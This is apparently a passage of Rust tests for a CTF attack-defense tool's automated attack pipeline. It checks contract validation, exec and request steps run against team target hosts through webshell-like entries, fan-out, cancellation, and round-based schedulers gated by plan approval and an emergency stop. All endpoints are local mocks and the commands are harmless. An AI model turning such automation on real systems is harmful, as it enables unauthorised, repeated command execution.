// 流水线攻击引擎（批次三 B——契约数据文件 + 扇出 + 运行实例控制）
// ---------------------------------------------------------------------------

fn write_pipe(env: &TestEnv, v: &serde_json::Value) {
    let dir = env.config_dir.join("pipes");
    std::fs::create_dir_all(&dir).unwrap();
    let id = v["pipe_id"].as_str().unwrap();
    std::fs::write(dir.join(format!("{id}.json")), v.to_string()).unwrap();
}

/// 轮询运行实例到终态（worker 是独立线程——30s 上限防挂死；重负载机器
/// 下三连 HTTP 往返 + 轮询可能远超 10s）。
fn wait_terminal(engine: &crate::engine::Engine, run_id: &str) -> serde_json::Value {
    for _ in 0..600 {
        let v = engine.pipe_run_get(run_id).unwrap();
        if v["status"].as_str() != Some(crate::model::pipe_run_status::RUNNING) {
            return v;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    panic!("运行实例 30s 未到终态: {run_id}");
}

/// 黑洞端点：accept 一次后持住连接 2.5s 不回包（客户端 1s 超时——慢步给
/// 取消旗标留生效窗口；线程自持，测试进程退出自然回收）。
fn spawn_blackhole_endpoint() -> String {
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let addr = listener.local_addr().unwrap();
    std::thread::spawn(move || {
        if let Ok((sock, _)) = listener.accept() {
            std::thread::sleep(std::time::Duration::from_millis(2500));
            drop(sock);
        }
    });
    format!("http://{addr}/gc.php")
}

#[test]
fn pipe_validate_arms_and_save_list_get_roundtrip() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let base = |pipe_id: &str, steps: serde_json::Value| {
        serde_json::json!({
            "schema_version": 1, "pipe_id": pipe_id, "title": "T",
            "risk": "high", "note": "", "steps": steps
        })
    };
    let parse =
        |v: serde_json::Value| -> crate::model::PipeDef { serde_json::from_value(v).unwrap() };

    // 未知占位符（typo）拒——错误里带名字与已知表。
    let def = parse(base(
        "p-a",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "request",
            "args": {"url": "http://x/{usr}"}
        }]),
    ));
    let e = def.validate().unwrap_err();
    assert!(e.contains("占位符") && e.contains("usr"), "{e}");

    // ${HOME} shell 变量语法豁免——不算占位符。
    let def = parse(base(
        "p-b",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "exec",
            "args": {"cmd": "echo ${HOME}"}
        }]),
    ));
    assert!(def.validate().is_ok(), "{:?}", def.validate());

    // 降级链 v2：重复 retry 臂拒 / retry:0 拒 / retry:11 拒 / 非法语法拒 /
    // 单条 retry 合法 / entry:alt 仅 exec 步（request 拒 exec 合法）/
    // ai:takeover 契约确认闸（无 ack 拒带 ack 合法）/ takeover 后缀臂拒。
    let def = parse(base(
        "p-c",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "request", "args": {"url": "u"},
            "degrade": ["retry:2", "retry:3"]
        }]),
    ));
    let e = def.validate().unwrap_err();
    assert!(e.contains("retry 臂至多一条"), "{e}");
    for bad in ["retry:0", "retry:11", "backup"] {
        let def = parse(base(
            "p-d",
            serde_json::json!([{
                "step_id": "s", "title": "s", "kind": "request", "args": {"url": "u"},
                "degrade": [bad]
            }]),
        ));
        assert!(def.validate().is_err(), "{bad} 应拒");
    }
    let def = parse(base(
        "p-e",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "request", "args": {"url": "u"},
            "degrade": ["retry:3"]
        }]),
    ));
    assert!(def.validate().is_ok(), "{:?}", def.validate());
    // entry:alt 仅 exec 步合法。
    let def = parse(base(
        "p-g",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "request", "args": {"url": "u"},
            "degrade": ["entry:alt"]
        }]),
    ));
    let e = def.validate().unwrap_err();
    assert!(e.contains("entry:alt") && e.contains("仅 exec 步"), "{e}");
    let def = parse(base(
        "p-h",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"},
            "degrade": ["entry:alt"]
        }]),
    ));
    assert!(def.validate().is_ok(), "{:?}", def.validate());
    // ai:takeover 契约确认闸（默认禁止——无 ack 拒）。
    let mk_takeover = |ack: bool| {
        let mut v = base(
            "p-i",
            serde_json::json!([{
                "step_id": "s", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"},
                "degrade": ["ai:takeover"]
            }]),
        );
        if ack {
            v["takeover_ack"] = serde_json::json!(true);
        }
        parse(v)
    };
    let e = mk_takeover(false).validate().unwrap_err();
    assert!(e.contains("takeover_ack") && e.contains("默认禁止"), "{e}");
    assert!(mk_takeover(true).validate().is_ok());
    // takeover 必须是链尾臂。
    let def = parse({
        let mut v = base(
            "p-j",
            serde_json::json!([{
                "step_id": "s", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"},
                "degrade": ["ai:takeover", "retry:1"]
            }]),
        );
        v["takeover_ack"] = serde_json::json!(true);
        v
    });
    let e = def.validate().unwrap_err();
    assert!(e.contains("链尾"), "{e}");

    // script/harvest schema 合法（声明位——pipe_run 执行面才拒）。
    let def = parse(base(
        "p-f",
        serde_json::json!([
            {"step_id": "sc", "title": "s", "kind": "script", "args": {}},
            {"step_id": "hv", "title": "h", "kind": "harvest", "args": {}}
        ]),
    ));
    assert!(def.validate().is_ok(), "{:?}", def.validate());

    // 保存即校验：合法写透 + 清单/详情可读；非法拒存且不落盘。
    let ok = parse(base(
        "p-ok",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "exec", "args": {"cmd": "{cmd}"}
        }]),
    ));
    let v = engine.pipe_save(ok).unwrap();
    assert_eq!(v["saved"], true);
    let l = engine.pipe_list().unwrap();
    assert_eq!(l["count"], 1);
    let g = engine.pipe_get("p-ok").unwrap();
    assert_eq!(g["steps"][0]["step_id"], "s");
    assert!(engine.pipe_get("p-ghost").is_err());
    assert!(!env.config_dir.join("pipes").join("p-ghost.json").exists());

    let bad = parse(base(
        "p-a",
        serde_json::json!([{
            "step_id": "s", "title": "s", "kind": "request",
            "args": {"url": "http://x/{usr}"}
        }]),
    ));
    let e = engine.pipe_save(bad).unwrap_err();
    assert!(e.contains("占位符"), "{e}");
    assert!(
        !env.config_dir.join("pipes").join("p-a.json").exists(),
        "非法拒存不落盘"
    );

    // 目录缺席 = 零契约非错误；坏包不炸清单、诚实列 errors。
    let env2 = make_env(None);
    let engine2 = engine_at(&env2, None, no_estop());
    let l = engine2.pipe_list().unwrap();
    assert_eq!(l["count"], 0);
    write_pipe(
        &env2,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-bad", "title": "B",
            "risk": "beyond", "note": "",
            "steps": [{"step_id": "s", "title": "s", "kind": "exec", "args": {}}]
        }),
    );
    let l = engine2.pipe_list().unwrap();
    assert_eq!(l["count"], 0);
    assert_eq!(l["errors"][0]["file"], "p-bad.json");
}

#[test]
fn pipe_run_chain_happy_and_upfront_gates() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (exec_url, exec_srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let (req_url, req_srv) = spawn_exec_endpoint(1, "PONG".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &exec_url);
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-chain", "title": "链式流水线",
            "risk": "high", "note": "", "vars": [],
            "steps": [
                {"step_id": "ex", "title": "执行", "kind": "exec", "args": {"cmd": "{cmd}"}},
                {"step_id": "rq", "title": "回传", "kind": "request",
                 "args": {"url": req_url, "method": "GET"},
                 "expect": {"output_contains": ["PONG"]}}
            ]
        }),
    );

    // 未接线步型前置拒（fail-loud 不半执行）——批次 D 后 script 已接线，
    // 未接线面只剩 harvest（批次 E 落地）。
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-script", "title": "S",
            "risk": "low", "note": "",
            "steps": [{"step_id": "sc", "title": "s", "kind": "harvest", "args": {}}]
        }),
    );
    let e = engine
        .pipe_run(
            "p-script",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("未接线步型") && e.contains("harvest"), "{e}");

    // 空目标清单。
    let e = engine
        .pipe_run(
            "p-chain",
            &[],
            &[],
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("目标清单空"), "{e}");

    // {cmd} 契约缺命令（入口对齐臂先过——传合法入口隔离出命令臂）。
    let e = engine
        .pipe_run(
            "p-chain",
            std::slice::from_ref(&t.target_id),
            &[],
            Some(&eid),
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("{cmd}"), "{e}");

    // 未知契约。
    let e = engine
        .pipe_run(
            "p-ghost",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("契约不存在"), "{e}");

    // 未知目标（锚点解析 fail-loud 在任何线程发出前）。
    let e = engine
        .pipe_run(
            "p-chain",
            &["t-ghost".to_string()],
            &[],
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("目标"), "{e}");

    // 入口未声明执行通道。
    let (u2, _s2) = spawn_exec_endpoint(1, "x".to_string());
    let eid_plain = engine
        .entry_add(
            Some(&t.target_id),
            "entry",
            "plain",
            &u2,
            None,
            BTreeMap::new(),
            None,
            None,
            None,
        )
        .unwrap()["entry_id"]
        .as_str()
        .unwrap()
        .to_string();
    let e = engine
        .pipe_run(
            "p-chain",
            std::slice::from_ref(&t.target_id),
            &[],
            Some(&eid_plain),
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("未声明执行通道"), "{e}");

    // entry_ids 长度失配。
    let e = engine
        .pipe_run(
            "p-chain",
            std::slice::from_ref(&t.target_id),
            &["e1".to_string(), "e2".to_string()],
            None,
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("一一对应"), "{e}");

    // 快乐链：exec + request 两步全过（attempts 含首发 = 1）。
    let v = engine
        .pipe_run(
            "p-chain",
            std::slice::from_ref(&t.target_id),
            &[],
            Some(&eid),
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    assert_eq!(v["dispatched"], 1);
    let run_id = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], "done");
    assert_eq!(r["ok"], true);
    let steps = r["steps"].as_array().unwrap();
    assert_eq!(steps.len(), 2);
    assert_eq!(steps[0]["step_id"], "ex");
    assert_eq!(steps[0]["output"], "gc");
    assert_eq!(steps[0]["expect_ok"], true);
    assert_eq!(steps[0]["attempts"], 1);
    assert_eq!(steps[1]["code"], 200);
    assert_eq!(steps[1]["output"], "PONG");
    assert_eq!(steps[1]["expect_ok"], true);
    let _ = exec_srv.join().unwrap();
    let _ = req_srv.join().unwrap();

    // 终态实例再取消 → 诚实拒（不幂等假成功）。
    let e = engine.pipe_cancel(&run_id).unwrap_err();
    assert!(e.contains("不在执行中"), "{e}");

    // 历史投影。
    let h = engine.pipe_runs().unwrap();
    assert_eq!(h["count"], 1);
    assert_eq!(h["items"][0]["pipe_id"], "p-chain");
    assert_eq!(h["items"][0]["status"], "done");

    // estop 前置拒。
    let engine2 = engine_at(&env, None, Arc::new(AtomicBool::new(true)));
    let e = engine2
        .pipe_run(
            "p-chain",
            std::slice::from_ref(&t.target_id),
            &[],
            Some(&eid),
            Some("id"),
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap_err();
    assert!(e.contains("急停"), "{e}");
}

#[test]
fn pipe_run_fanout_two_targets_shared_context() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t1 = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let t2 = engine.target_add("TeamB", "10.0.0.8").unwrap();
    // request 步端点收 2 发（每目标 1 次）。
    let (req_url, req_srv) = spawn_exec_endpoint(2, "PONG".to_string());
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-fan", "title": "扇出",
            "risk": "medium", "note": "",
            "steps": [{"step_id": "rq", "title": "r", "kind": "request",
                       "args": {"url": req_url, "method": "POST", "body": "t={target_host}"},
                       "expect": {"output_contains": ["PONG"]}}]
        }),
    );
    // 无 exec 步契约不需要入口——扇出双目标共用契约。
    let v = engine
        .pipe_run(
            "p-fan",
            &[t1.target_id.clone(), t2.target_id.clone()],
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    assert_eq!(v["dispatched"], 2);
    let ids: Vec<String> = v["runs"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["run_id"].as_str().unwrap().to_string())
        .collect();
    assert_eq!(ids.len(), 2);
    for rid in &ids {
        let r = wait_terminal(&engine, rid);
        assert_eq!(r["status"], "done", "{rid}");
        assert!(r["target_id"].as_str().is_some());
    }
    // {target_host} 占位符按目标锚点注入——两实例各自携带自己的 host。
    let captured = req_srv.join().unwrap();
    assert_eq!(captured.len(), 2);
    let joined = captured.join("\n");
    assert!(joined.contains("t=10.0.0.7"), "{joined}");
    assert!(joined.contains("t=10.0.0.8"), "{joined}");
}

#[test]
fn pipe_run_expect_miss_abort_and_retry_degrade() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();

    // abort：step1 expect 未命中（缺省 on_fail=abort）→ 失败步记录后裁后续。
    let (u1, s1) = spawn_exec_endpoint(1, "NOPE".to_string());
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-abort", "title": "A",
            "risk": "medium", "note": "",
            "steps": [
                {"step_id": "a", "title": "a", "kind": "request", "args": {"url": u1},
                 "expect": {"output_contains": ["MISS"]}},
                {"step_id": "b", "title": "b", "kind": "request", "args": {"url": u1}}
            ]
        }),
    );
    let v = engine
        .pipe_run(
            "p-abort",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &rid);
    assert_eq!(r["status"], "failed");
    assert!(!r["ok"].as_bool().unwrap());
    let steps = r["steps"].as_array().unwrap();
    assert_eq!(steps.len(), 1, "失败步记录，后续裁");
    assert_eq!(steps[0]["expect_ok"], false);
    let notes = r["notes"].as_array().unwrap();
    let joined = notes
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(joined.contains("abort"), "{joined}");
    let _ = s1.join().unwrap();

    // retry:2：request 步 expect 三连败 → attempts = 1 + 2。
    let (u2, s2) = spawn_exec_endpoint(3, "STILL-NO".to_string());
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-retry", "title": "R",
            "risk": "medium", "note": "",
            "steps": [
                {"step_id": "r", "title": "r", "kind": "request", "args": {"url": u2},
                 "expect": {"output_contains": ["MISS"]}, "degrade": ["retry:2"]}
            ]
        }),
    );
    let v = engine
        .pipe_run(
            "p-retry",
            std::slice::from_ref(&t.target_id),
            &[],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &rid);
    assert_eq!(r["status"], "failed");
    assert_eq!(r["steps"][0]["attempts"], 3, "首发 + 重试 2 = 3");
    let notes = r["notes"].as_array().unwrap();
    let joined = notes
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        joined.contains("retry:2") && joined.contains("仍失败"),
        "{joined}"
    );
    let _ = s2.join().unwrap();
}

#[test]
fn pipe_cancel_mid_run_and_honest_surface() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (u1, _s1) = spawn_exec_endpoint(1, "OUT slow END".to_string());
    let hole = spawn_blackhole_endpoint();
    let eid = add_exec_entry(&engine, &t.target_id, &u1);
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-slow", "title": "慢",
            "risk": "high", "note": "",
            "steps": [
                {"step_id": "ex", "title": "e", "kind": "exec", "args": {"cmd": "{cmd}"}},
                {"step_id": "rq", "title": "r", "kind": "request", "args": {"url": hole}}
            ]
        }),
    );
    // timeout_secs=1：步1 撞黑洞端点 ~1s 超时——取消旗标在窗口内置位。
    let v = engine
        .pipe_run(
            "p-slow",
            std::slice::from_ref(&t.target_id),
            &[],
            Some(&eid),
            Some("id"),
            Some(1),
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    engine.pipe_cancel(&rid).unwrap();
    let r = wait_terminal(&engine, &rid);
    assert_eq!(r["status"], "cancelled");
    assert!(!r["ok"].as_bool().unwrap());
    let steps = r["steps"].as_array().unwrap();
    assert!(
        steps.len() <= 1,
        "取消点后的步骤全裁（取消即刻生效，步1 可能已完成）"
    );
    let notes = r["notes"].as_array().unwrap();
    let joined = notes
        .iter()
        .map(|n| n.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(joined.contains("操作员取消"), "{joined}");
    // 不 join s1：取消旗标可能在 worker 首步检查前抢先置位——步1 未执行，
    // 端点收不到任何连接，join 会永久阻塞。泄漏该线程无害（进程退出回收）；
    // 断言已兼容两种结局（steps.len() 0 或 1）。
}

#[test]
fn pipe_runs_cap_prunes_oldest() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let dir = env.data_dir.join("attack").join("pipe_runs");
    let mk = |i: usize| crate::model::PipeRun {
        schema_version: 1,
        run_id: format!("prun-old-{i:04}"),
        pipe_id: "p".to_string(),
        pipe_title: "t".to_string(),
        risk: "low".to_string(),
        status: "done".to_string(),
        entry_id: None,
        target_id: None,
        steps_total: 0,
        started_ms: i as u64,
        finished_ms: Some(i as u64),
        ok: true,
        steps: Vec::new(),
        notes: Vec::new(),
    };
    for i in 0..201 {
        crate::store::PipeRunStore::save(&dir, &mk(i)).unwrap();
    }
    // 清单触发帽裁（终态收口之外的兜底触发点）→ 201 裁到 200。
    let h = engine.pipe_runs().unwrap();
    assert_eq!(h["count"], 200, "帽裁后恰 200");
    let ids: Vec<&str> = h["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["run_id"].as_str().unwrap())
        .collect();
    assert!(!ids.contains(&"prun-old-0000"), "最旧被裁");
    assert!(ids.contains(&"prun-old-0200"), "最新保留");
}

// ---------------------------------------------------------------------------
// 计划/调度（批次三 C——免审自动化闸链 + 三触发型调度器）
// ---------------------------------------------------------------------------

/// 毫秒 → RFC3339 UTC 规范形（"YYYY-MM-DDTHH:MM:SSZ"——parse_rfc3339_ms
/// 可解析；timeutil 只有解析器没有格式化器，测试自备 civil_from_days）。
fn rfc3339_utc(ms: u64) -> String {
    let secs = ms / 1000;
    let days = (secs / 86_400) as i64;
    let rem = secs % 86_400;
    let (h, mi, s) = (rem / 3600, (rem % 3600) / 60, rem % 60);
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let mo = if mp < 10 { mp + 3 } else { mp - 9 };
    let y = if mo <= 2 {
        yoe + era * 400 + 1
    } else {
        yoe + era * 400
    };
    format!("{y:04}-{mo:02}-{d:02}T{h:02}:{mi:02}:{s:02}Z")
}

/// 计划构造（引擎管理字段留空——plan_save 钉死 status/approved/created）。
fn mk_plan(plan_id: &str, cover: &[&str]) -> crate::model::Plan {
    crate::model::Plan {
        schema_version: crate::model::PLAN_SCHEMA_VERSION,
        plan_id: plan_id.to_string(),
        title: "批次三测试计划".to_string(),
        note: String::new(),
        cover: cover.iter().map(|s| s.to_string()).collect(),
        status: String::new(),
        approved: None,
        revoked: None,
        created_ms: 0,
        updated_ms: None,
    }
}

/// 调度构造（interval_secs 默认取合法下限；运行态留空——引擎回写。
/// entry_id 必带：pipe_run 的 exec 入口对齐臂要求 entry_ids/entry_id 二选一）。
#[allow(clippy::too_many_arguments)]
fn mk_sched(
    sched_id: &str,
    kind: &str,
    plan_id: &str,
    pipe_id: &str,
    entry_id: &str,
    targets: &[String],
) -> crate::model::Schedule {
    crate::model::Schedule {
        schema_version: crate::model::SCHED_SCHEMA_VERSION,
        sched_id: sched_id.to_string(),
        title: "批次三测试调度".to_string(),
        kind: kind.to_string(),
        enabled: false,
        plan_id: plan_id.to_string(),
        pipe_id: pipe_id.to_string(),
        target_ids: targets.to_vec(),
        entry_ids: Vec::new(),
        entry_id: Some(entry_id.to_string()),
        cmd: Some("id".to_string()),
        timeout_secs: None,
        vars: BTreeMap::new(),
        round_offset_secs: 0,
        interval_secs: crate::model::SCHED_INTERVAL_MIN_SECS,
        cooldown_secs: 0,
        last_fired_ms: None,
        last_round_fired: None,
        last_result: None,
    }
}

/// 档案补 scoring.round（重写 sample-ctf 单档案——resolve(None) 单档案直选，
/// 无需 registry 指针；轮次时长固定 1h）。
fn write_round_profile(env: &TestEnv, start_rfc3339: &str) {
    let p = serde_json::json!({
        "profile_version": 1, "profile_id": "sample-ctf", "title": "样例赛制",
        "environment": {
            "扫描根默认": env.scan_root.to_string_lossy().replace('\\', "/"),
            "排除目录": ["excluded_dir/"]
        },
        "scoring": {"round": {"开赛时刻": start_rfc3339, "轮次时长": "1h"}},
        "terminology": {"得分物": "flag"}
    });
    std::fs::write(
        env.config_dir.join("profiles").join("sample-ctf.json"),
        p.to_string(),
    )
    .unwrap();
}

fn fired_events(env: &TestEnv, type_: &str) -> Vec<serde_json::Value> {
    read_event_lines(env)
        .into_iter()
        .filter(|e| e["type"] == type_)
        .collect()
}

fn simple_exec_pipe(pipe_id: &str, title: &str) -> serde_json::Value {
    serde_json::json!({
        "schema_version": 1, "pipe_id": pipe_id, "title": title,
        "risk": "high", "note": "", "vars": [],
        "steps": [{"step_id": "ex", "title": "执行", "kind": "exec",
                   "args": {"cmd": "{cmd}"}}]
    })
}

#[test]
fn sched_round_anchored_fire_once_no_double() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-r", "轮发"));

    // 开赛 90 分钟前锚（1h 轮次——当前第 2 轮；偏移 0 → 发车点已过即发）。
    let start = crate::timeutil::now_ms() - 90 * 60_000;
    write_round_profile(&env, &rfc3339_utc(start));

    let saved = engine.plan_save(mk_plan("pl-r", &["s-r"])).unwrap();
    assert_eq!(
        saved["plan"]["status"],
        crate::model::plan_status::PROPOSED,
        "新计划恒 proposed"
    );
    let sched = mk_sched(
        "s-r",
        crate::model::sched_kind::ROUND,
        "pl-r",
        "p-r",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();

    // 未批准 → enable 拒（红线：免审自动化必须持批准计划）。
    let e = engine.schedule_enable("s-r").unwrap_err();
    assert!(e.contains("未批准"), "{e}");
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["enabled"],
        false,
        "拒绝路径不落 enabled"
    );

    engine.plan_approve("pl-r", "考核员").unwrap();
    engine.schedule_enable("s-r").unwrap();
    engine.sched_tick();

    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(item["enabled"], true);
    assert_eq!(item["last_round_fired"], 2, "发车轮次回写");
    assert_eq!(item["last_result"]["ok"], true);
    let run_id = item["last_result"]["runs"][0]["run_id"]
        .as_str()
        .unwrap()
        .to_string();

    // 事件留痕：sched.fired 恰一条 + round/plan 号；首发无 missed。
    let fired = fired_events(&env, crate::model::event_type::SCHED_FIRED);
    assert_eq!(fired.len(), 1);
    assert_eq!(fired[0]["payload"]["round"], 2);
    assert_eq!(fired[0]["payload"]["plan_id"], "pl-r");
    assert!(fired_events(&env, crate::model::event_type::SCHED_MISSED).is_empty());

    // 同轮再 tick：不双发（last_round_fired >= round 闸）。
    engine.sched_tick();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1,
        "同轮不双发"
    );
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["last_round_fired"],
        2
    );

    // 发出的运行实例真实跑到终态。
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], crate::model::pipe_run_status::DONE);
    let _ = srv.join().unwrap();
}

#[test]
fn sched_round_missed_rounds_skipped_with_event() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-r2", "轮发二"));

    // 开赛 5.5h 前（1h 轮次 → 当前第 6 轮）。
    let start = crate::timeutil::now_ms() - 330 * 60_000;
    write_round_profile(&env, &rfc3339_utc(start));

    engine.plan_save(mk_plan("pl-r2", &["s-r2"])).unwrap();
    engine.plan_approve("pl-r2", "考核员").unwrap();
    let sched = mk_sched(
        "s-r2",
        crate::model::sched_kind::ROUND,
        "pl-r2",
        "p-r2",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();
    engine.schedule_enable("s-r2").unwrap();

    // 手写运行态：上次发车停在第 3 轮（模拟停机跨轮；mtime 变化 → 缓存失效
    // 重读，外改生效）。
    let path = env.config_dir.join("schedules.json");
    let mut scheds = read_json(&path);
    scheds["schedules"][0]["last_round_fired"] = serde_json::json!(3);
    std::fs::write(&path, scheds.to_string()).unwrap();

    engine.sched_tick();

    let events = read_event_lines(&env);
    let missed: Vec<_> = events
        .iter()
        .filter(|e| e["type"] == crate::model::event_type::SCHED_MISSED)
        .collect();
    assert_eq!(missed.len(), 1, "跨轮跳过必须留痕");
    assert_eq!(missed[0]["payload"]["missed_rounds"][0], 4);
    assert_eq!(missed[0]["payload"]["missed_rounds"][1], 5);
    assert_eq!(missed[0]["payload"]["resumed_at_round"], 6);
    let fired: Vec<_> = events
        .iter()
        .filter(|e| e["type"] == crate::model::event_type::SCHED_FIRED)
        .collect();
    assert_eq!(fired.len(), 1, "只发当轮——错过轮次不补发");
    assert_eq!(fired[0]["payload"]["round"], 6);
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["last_round_fired"],
        6
    );
    let _ = srv.join().unwrap();
}

#[test]
fn sched_interval_rearm_estop_pause_and_resume() {
    let flag = Arc::new(AtomicBool::new(false));
    let env = make_env(None);
    let engine = engine_at(&env, None, flag.clone());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-i", "间隔发"));

    engine.plan_save(mk_plan("pl-i", &["s-i"])).unwrap();
    engine.plan_approve("pl-i", "考核员").unwrap();
    let sched = mk_sched(
        "s-i",
        crate::model::sched_kind::INTERVAL,
        "pl-i",
        "p-i",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();
    engine.schedule_enable("s-i").unwrap();

    // 装载即重臂：启用后立刻 tick 不发（锚点 = 启用时刻，历史欠账不补）。
    engine.sched_tick();
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["last_fired_ms"],
        serde_json::Value::Null
    );
    assert!(fired_events(&env, crate::model::event_type::SCHED_FIRED).is_empty());

    // 重臂锚回拨 31s（> 30s 下限）→ 到点发车。
    *engine.sched_rearm.lock().get_mut("s-i").unwrap() -= 31_000;
    engine.sched_tick();
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert!(item["last_fired_ms"].as_u64().unwrap() > 0, "发车时刻回写");
    assert_eq!(item["last_result"]["ok"], true);
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1
    );

    // 刚发完立刻再 tick：anchor = max(rearm, last_fired) → 间隔闸不再发。
    engine.sched_tick();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1,
        "间隔未到不重发"
    );

    // estop：调度暂停注记投影可见；release 后注记清、不补发。
    flag.store(true, Ordering::SeqCst);
    engine.sched_tick();
    let pause = engine.scheduler_projection()["pause"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(pause.contains("急停"), "{pause}");
    assert_eq!(
        engine.schedule_list().unwrap()["scheduler"]["pause"],
        pause,
        "schedule_list 与 status 投影同源"
    );
    flag.store(false, Ordering::SeqCst);
    engine.sched_tick();
    assert_eq!(
        engine.scheduler_projection()["pause"],
        "",
        "release 后注记清"
    );
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1,
        "恢复不补发历史欠账"
    );
    let _ = srv.join().unwrap();
}

#[test]
fn sched_event_reset_hook_queue_cooldown_and_coverage() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t1 = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let t2 = engine.target_add("TeamB", "10.0.0.8").unwrap();
    let (url, srv) = spawn_exec_endpoint(3, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t1.target_id, &url);
